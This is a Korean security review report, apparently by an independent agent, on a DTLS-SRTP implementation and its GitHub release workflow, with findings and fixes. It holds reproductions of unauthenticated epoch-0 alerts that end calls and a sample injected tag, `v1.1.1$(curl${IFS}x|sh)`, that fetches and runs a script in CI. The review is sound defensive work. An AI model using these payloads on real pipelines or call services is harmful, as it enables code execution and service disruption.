# M6 검수: 보안 관점 (G-01)

검수일: 2026-12-11. 독립 에이전트가 자기 작업 트리에서 main `aeea641`을 봤다. 범위는 `ea0b582..aeea641`이다. 아래는 에이전트 보고서 원문이다.

## 판정: 조건부 승인

| 심각도 | 개수 |
|---|---|
| P0 | 0 |
| P1 | 1 |
| P2 | 3 |

S1을 고치면 승인한다. 새 암호 코드(PRF, 키 스케줄, EMS, exporter, AES-GCM 논스, 재생 창, 지문 확인)에서 결함은 찾지 못했다. 지적은 모두 인증되지 않은 평문(epoch 0) 레코드를 다루는 방식에 관한 것이다.

## 확인한 범위

- 기준: `git diff ea0b582 aeea641`, 커밋 aeea641.
- 직접 읽은 코드
  - `dtls/` 전체: record.go, messages.go, conn.go, handshake.go, server.go, crypto.go
  - `media/dtls.go`, `media/srtp.go`의 `SetSRTP`
  - `mediasrv/server.go`: `applyDTLS`, `dtlsDone`, `where`
  - `mctl/ops.go`(DTLSArgs), `sdp/dtls.go`, `b2b/rekey.go`
  - `.github/workflows/release.yml`, `deploy/docker/Dockerfile`, `deploy/systemd/*.service`, `*.env`, `install.sh`
  - `internal/buildinfo`, `cmd/vbgw/heapprof_soak.go`
- 실행한 것
  - `go test -race ./dtls ./media ./mediasrv`
  - OpenSSL 3 교차 시험(`TestOpenSSLServer`, `TestOpenSSLClient`, 통과)
  - `FuzzRecords`, `FuzzHandshake`, `FuzzExtensions` 각 20초(크래시 0)
  - 재현용 임시 시험과 수정안 적용 후 전체 시험(통과). 임시로 바꾼 것은 모두 되돌렸다.

## 지적

### S1 (P1): 핸드셰이크가 끝난 뒤에도 평문 epoch 0 경보와 핸드셰이크 메시지로 연관이 끝난다

- **위치**: `dtls/handshake.go:40-41`(`record`의 `case 0:`), `:64-75`(`alertRecord`), `:78-80`(재협상 거부가 클라이언트의 epoch 1에만 적용됨)
- **내용**
  - `stDone` 뒤에도 epoch 0 레코드를 인증 없이 처리한다.
  - 15바이트짜리 평문 경보 하나(`15 fefd 0000 …  0002 02 28`, 또는 close_notify)면 `c.st = stFailed`가 된다.
  - 다음 `message_seq`를 가진 평문 핸드셰이크 메시지 하나도 `drain`에서 `serverMessage`/`clientMessage`로 가서 `errHandshake`로 끝난다.
- **영향**: 통화가 끊긴다.
  - `media/dtls.go:236`의 `dtlsEnd`가 `s.sec.Store(nil)`을 호출해 SRTP 송수신을 멈춘다.
  - 이어서 `mediasrv` `dtlsDone`이 `EvDTLSFailed`를 보내고, B2B가 BYE(`Reason: SIP;cause=488;text="dtls alert"`)를 보낸다.
  - 공격자에게 필요한 것은 출발지 주소를 상대의 IP:포트(SDP 또는 ICE 지명 경로, `handleDTLS`의 `from != d.peer` 검사)로 위조한 UDP 패킷 한 개다. 키는 필요 없다.
  - 이 값들은 SDP를 본 사람이면 알고, 경로 위의 공격자도 안다.
  - DTLS-SRTP가 보장해야 할 "키 없이는 미디어를 방해할 수 없다"는 경계를 깬다. OpenSSL은 현재 epoch가 아닌 레코드를 버린다.
- **재현**(임시 시험, 결과 확인)

```go
p := newPair(t, Config{}, Config{}); p.run(5 * time.Second); p.checkKeys()
_, errC := p.c.Handle(appendPlain(nil, ctAlert, 99, []byte{2, alertHandshake}), "s", p.now)
_, errS := p.s.Handle(appendPlain(nil, ctAlert, 99, []byte{1, alertClose}), "c", p.now)
// 결과: client err=dtls: peer alert 40 done=false; server err=dtls: peer sent close_notify done=false
m := fullMessage(hsClientHello, p.s.recvSeq, nil)
_, errS = p.s.Handle(appendPlain(nil, ctHandshake, 99, m), "c", p.now)
// 결과: dtls: handshake failure
```

- **Before** (`dtls/handshake.go:40`)

```go
	switch r.epoch {
	case 0:
	case 1:
```

- **After**

```go
	switch r.epoch {
	case 0:
		if c.st == stDone {
			return nil, false // 완료 뒤에는 인증된 epoch 1만 받는다 (RFC 6347 §4.1, DTL-015)
		}
	case 1:
```

- **수정안 검증**: 위 수정을 넣고 `go test -race ./dtls ./media ./mediasrv`를 돌렸다. OpenSSL 교차 시험과 손실·재전송 시험을 포함해 모두 통과했다.
  - 서버의 마지막 비행 재전송은 클라이언트가 epoch 1 Finished를 다시 보낼 때 일어나므로 영향이 없다.
  - 클라이언트는 완료 시점에 `flight`를 비우므로 epoch 0이 더 필요 없다.
  - 이 경우를 다루는 회귀 시험(`// req: DTL-015`)을 추가해야 한다.

### S2 (P2): 쿠키 확인 전의 패킷 하나로 서버 핸드셰이크가 실패한다 (DTL-014 "상태 없음" 위반)

- **위치**: `dtls/server.go:24-27`, `dtls/handshake.go:91-93, 96-106`
- **내용**
  - `sWaitHello` 상태에서 다음 패킷은 모두 `c.fail`로 끝난다.
    - 깨진 ClientHello(`parseClientHello` 실패)
    - ClientHello가 아닌 메시지
    - 조각난 메시지
    - 헤더 길이가 맞지 않는 메시지
  - 쿠키 없는 ClientHello에 대해서는 상태를 만들지 않는다는 것이 DTL-014인데, 쿠키 확인 전 패킷 하나가 연관 전체를 끝낸다.
  - 결과는 488 BYE다.
  - 핸드셰이크 도중에는 기대하는 `message_seq`에 넣은 위조 조각이나 `ErrLimit`(조각 5개 × 16 KB)으로도 같은 일이 생긴다. DTLS 1.2의 epoch 0 전체가 가진 한계이므로 쿠키 전 단계만 고칠 것을 권한다.
  - 공격 조건은 S1과 같다(경로 주소 위조). 영향 시간이 핸드셰이크 구간으로 짧아서 P2로 둔다.
- **재현**: 깨진 ClientHello(`fe fd 01`)를 넣은 결과 `err=dtls: decode error st=12(stFailed)`. 이어서 진짜 클라이언트로 `run` 했을 때 `s done=false errS=dtls: decode error`.
- **Before**

```go
// server.go
	m, err := parseClientHello(body)
	if err != nil {
		return c.fail(err, alertFor(err))
	}
// handshake.go handshakeRecord
		if len(b) < hsHdr+n || total > maxMessage || off+n > total {
			return c.fail(errDecode, alertDecode), again
		}
```

- **After**

```go
// server.go
	m, err := parseClientHello(body)
	if err != nil {
		return nil // 쿠키 확인 전: 버리고 상태를 남기지 않는다 (DTL-014)
	}
// handshake.go handshakeRecord
		if c.st == sWaitHello && (typ != hsClientHello || off != 0 || n != total || len(b) < hsHdr+n) {
			return nil, false // 쿠키 전에는 상태를 만들지도 끝내지도 않는다 (DTL-014)
		}
		if len(b) < hsHdr+n || total > maxMessage || off+n > total {
			return c.fail(errDecode, alertDecode), again
		}
```

- **수정안 검증**: 쓰레기 ClientHello와 엉뚱한 메시지를 먼저 넣은 뒤에도 정상 핸드셰이크가 완료되고 키가 맞는 것을 확인했다. 기존 시험도 모두 통과했다.

### S3 (P2): release.yml이 태그 이름을 셸 스크립트에 그대로 펼친다

- **위치**: `.github/workflows/release.yml:64`(`--build-arg VERSION=${{ steps.v.outputs.version }}`), 값의 출처는 `:33`
- **내용**
  - `version`은 `GITHUB_REF_NAME`이다.
  - 필터 `v*.*.*`의 `*`는 `/`만 빼고 모든 문자와 맞는다. git 태그 이름에는 `$ ( ) ; \` |`를 쓸 수 있다.
  - 그래서 `v1.1.1$(curl${IFS}x|sh)` 같은 태그를 push하면, `contents: write`와 `packages: write` 토큰을 가진 잡에서 명령이 실행된다. 단, 그 커밋에 같은 이름의 릴리스 노트가 있어야 한다.
  - 태그를 push하려면 이미 쓰기 권한이 있어야 하고, 그 권한이면 워크플로 파일 자체도 바꿀 수 있다. 그래서 권한 상승은 아니며, 심층 방어로 P2에 둔다.
  - 39행 `env:` 안의 펼침과 나머지 `"${GITHUB_REF_NAME}"` 사용은 안전하다.
- **재현**: 코드 검토만 했다. 실제 태그는 push하지 않았다.
- **Before**

```yaml
      - name: release notes exist
        run: test -s "docs/releases/${GITHUB_REF_NAME}.md"
...
              --build-arg VERSION=${{ steps.v.outputs.version }} --build-arg COMMIT=${{ steps.v.outputs.commit }} --build-arg DATE=${{ steps.v.outputs.date }} \
```

- **After**

```yaml
      - name: tag and release notes
        run: |
          [[ "${GITHUB_REF_NAME}" =~ ^v[0-9]+\.[0-9]+\.[0-9]+(-[0-9A-Za-z.]+)?$ ]] || { echo "bad tag" >&2; exit 1; }
          test -s "docs/releases/${GITHUB_REF_NAME}.md"
...
      - name: images
        env:
          VERSION: ${{ steps.v.outputs.version }}
          COMMIT: ${{ steps.v.outputs.commit }}
          DATE: ${{ steps.v.outputs.date }}
          OWNER: ${{ steps.v.outputs.owner }}
        run: |
          for t in vbgw vbgw-media sipproxy; do
            img="ghcr.io/${OWNER}/sipstack-$t"
            docker buildx build ... --build-arg "VERSION=${VERSION}" --build-arg "COMMIT=${COMMIT}" --build-arg "DATE=${DATE}" \
              -t "$img:${GITHUB_REF_NAME#v}" -t "$img:latest" --push .
          done
```

### S4 (P2): 릴리스 공급망 고정과 권한 범위

- **위치**: `.github/workflows/release.yml:10-12, 17, 20, 52-54`, `deploy/docker/Dockerfile:7-8`
- **내용**
  - 쓰기 토큰을 가진 잡이 서드파티 액션(`docker/*@v3`)을 움직이는 태그로 가져온다.
  - 베이스 이미지(`golang:1.26.1-bookworm`, `distroless/static-debian12:nonroot`)도 다이제스트가 아니다.
  - 태그가 다른 내용으로 바뀌면 GHCR 이미지와 릴리스 자산에 악성 코드가 들어갈 수 있다.
  - `go test -race ./...`가 `packages: write` 토큰이 있는 잡 안에서 돈다. checkout이 기본값(`persist-credentials: true`)이라 토큰이 `.git/config`에 남는다.
  - 같은 커밋의 코드이므로 신뢰 경계를 새로 넘지는 않는다. 그래도 PKG-010(재현 빌드)의 취지에 맞추려면 고정해야 한다.
- **Before**

```yaml
      - uses: actions/checkout@v4
        with:
          fetch-depth: 0
      - uses: docker/login-action@v3
```

```dockerfile
ARG GO_IMAGE=golang:1.26.1-bookworm
ARG RUN_IMAGE=gcr.io/distroless/static-debian12:nonroot
```

- **After**

```yaml
      - uses: actions/checkout@<40자 커밋 SHA> # v4.x.y
        with:
          fetch-depth: 0
          persist-credentials: false
      - uses: docker/login-action@<40자 커밋 SHA> # v3.x.y
```

```dockerfile
ARG GO_IMAGE=golang:1.26.1-bookworm@sha256:<digest>
ARG RUN_IMAGE=gcr.io/distroless/static-debian12:nonroot@sha256:<digest>
```

추가 권고: 시험을 `permissions: contents: read`인 별도 잡으로 나누고, 게시 잡이 `needs:`로 그 잡을 기다리게 한다.

## 문제없다고 확인한 것

- **PRF와 키 스케줄** (`crypto.go:31`, `handshake.go:379-398`)
  - TLS 1.2 P_SHA256이 맞고 `TestPRFVector`가 통과한다.
  - key expansion의 시드는 server_random+client_random이다.
  - 40바이트를 client_write_key, server_write_key, client IV(4), server IV(4)로 나눈다. AES-128-GCM에 MAC 키가 없는 구성과 맞다.
  - 서버 역할에서 송수신 방향을 맞게 바꾼다.
- **EMS (RFC 7627)**
  - session_hash는 ClientKeyExchange까지의 transcript다. 클라이언트 Certificate가 포함되고 CertificateVerify는 빠진다. 양쪽 모두 `keys()` 직전에 CKE를 붙인다.
  - ServerHello에서 EMS를 떼어 내는 하향 공격은 Finished가 transcript 전체를 덮으므로 잡힌다.
  - OpenSSL 3과의 교차 시험에서 EMS가 쓰인다.
- **exporter (RFC 5764 §4.2)**
  - 라벨은 `EXTRACTOR-dtls_srtp`, 시드는 client_random+server_random이고 컨텍스트는 없다. 길이는 60바이트다.
  - 클라이언트 키 [0:16], 서버 키 [16:32], 클라이언트 솔트 [32:46], 서버 솔트 [46:60]로 나눈다.
  - OpenSSL `-keymatexport` 값과 양쪽 역할에서 일치했다.
- **transcript와 Finished**
  - 첫 ClientHello와 HelloVerifyRequest는 transcript에서 빠진다(RFC 6347 §4.2.1).
  - 메시지는 조각을 합친 형태(offset 0, 길이 = 전체)로 넣는다.
  - Finished는 epoch 1에서만 받고(`msgEpoch != 1`이면 거부) `hmac.Equal`로 비교한다.
  - 서버 Finished는 클라이언트 Finished까지 덮는다.
- **상대 인증**
  - 서버는 항상 CertificateRequest를 보낸다. 상태 순서가 고정되어 있어 Certificate, CKE, CertificateVerify를 건너뛸 수 없다.
  - CertificateVerify 서명은 CKE까지의 transcript를 ECDSA P-256으로 확인한다.
  - 클라이언트는 ServerKeyExchange 서명을 인증서 키로 확인한다. 이 키는 지문을 먼저 확인한 뒤에만 쓴다.
  - 상대 키가 P-256이 아니면 거부한다.
- **지문 (RFC 8122)**
  - sha-256/384/512를 지원한다. 모르는 해시는 건너뛰고, 아는 해시가 하나도 없으면 실패한다.
  - 비교는 상수 시간이다. 미디어 단위 지문이 세션 단위보다 우선한다(`sdp/dtls.go:35`).
  - 지문 목록이 비어 있으면 `applyDTLS`가 거부한다.
- **ECDH**: `ecdh.Curve.NewPublicKey`가 곡선 위의 점인지 확인하고, X25519 저차수 점은 `ECDH` 오류로 잡힌다. pms는 쓰고 나서 `clear`한다.
- **AES-GCM 논스**
  - 명시적 논스는 epoch<<48|seq다. 재전송, 경보, 마지막 비행 재전송 모두 `nextSeq(1)`로 새 번호를 받는다.
  - 방향마다 키와 솔트가 다르다. 같은 키로 논스를 다시 쓰는 경로를 찾지 못했다.
  - AAD 길이는 평문 길이다.
- **재생 창**: 64개이고, 인증에 성공한 뒤에만 `mark`한다. 위조 레코드는 상태를 바꾸지 않는다(RFC 6347 §4.1.2.7, `TestReplayWindow`).
- **재조립과 파서**: 메시지 하나는 16 KB까지, 레그마다 64 KB까지다. `off+n > total`을 확인하고, `maxAhead`는 8이다. 같은 확장이 두 번 오면 거부한다. 퍼저 3종이 20초씩 크래시 없이 돌았다.
- **쿠키**: HMAC-SHA256(비밀값, 주소 ‖ 0 ‖ client_random)이다. 비밀값은 Conn마다 무작위다. HVR은 ClientHello의 레코드 순번을 쓰고, HVR이 ClientHello보다 작아서 증폭이 없다. 정상적인 쿠키 없는 ClientHello에는 상태를 만들지 않는다. 깨진 경우는 S2에서 다뤘다.
- **재협상과 재개**: 클라이언트는 완료 뒤 epoch 1 핸드셰이크를 무시한다. 서버는 새 메시지를 받으면 경보로 끝낸다. 상대가 이미 인증된 뒤이므로 문제없다. renegotiation_info에 데이터가 있으면 거부하고, 세션 ID 재개는 없다.
- **경로 묶기와 미디어 보류** (`media/dtls.go`): 핸드셰이크는 ICE가 지명한 경로나 SDP 주소에서 시작하고, 그 뒤로는 `d.peer`에서 온 것만 받는다. 키가 생기기 전에는 RTP/RTCP를 버리고 보내지도 않는다. 핸드셰이크 슬롯은 경로 주소에서 온 패킷만 차지하고, 시간 제한이나 완료, 해제 때 반납한다. 실패하면 `sec`를 비워 송수신을 멈춘다.
- **키 유출**: mctl `DTLSArgs`와 `AllocResult`에는 setup과 지문만 실린다. `Certificate.String`과 `SRTPKeys.String`은 키를 뺀다. 새 로그 줄은 `dtls.Result` 라벨만 남긴다.
- **SDES 재키잉 (SRT-026)**: 송신 키는 매번 `crypto/rand`로 새로 만든다. `SetSRTP`는 바뀌지 않은 방향의 문맥(ROC, 재생 창)을 그대로 둔다. 실패하면 Rollback 하고 이전 키를 계속 쓴다.
- **systemd**: 전용 사용자, `NoNewPrivileges`, `ProtectSystem=strict`, 빈 `CapabilityBoundingSet`, `@system-service` 필터, `MemoryDenyWriteExecute`, `UMask=0077`. 쓰기 가능한 경로는 `/var/lib/sipstack`뿐이다. env 파일은 0600 root:root이고, `/etc/sipstack`은 0750 root:sipstack이다. `install.sh`는 기존 env를 덮어쓰지 않는다.
- **Docker**: 다단계 빌드로 실행 단계는 distroless nonroot(65532)이고 셸이 없다. `.dockerignore`가 있고, 빌드 단계는 게시되지 않는다.
- **`heapprof_soak.go`**: `soakprof` 빌드 태그로만 들어가고 환경변수가 없으면 아무것도 하지 않는다. 힙 프로필에는 할당 스택만 담긴다.
- **`internal/buildinfo`**: 비밀값이 없고, 지표 라벨은 버전, 커밋, Go 버전뿐이다.
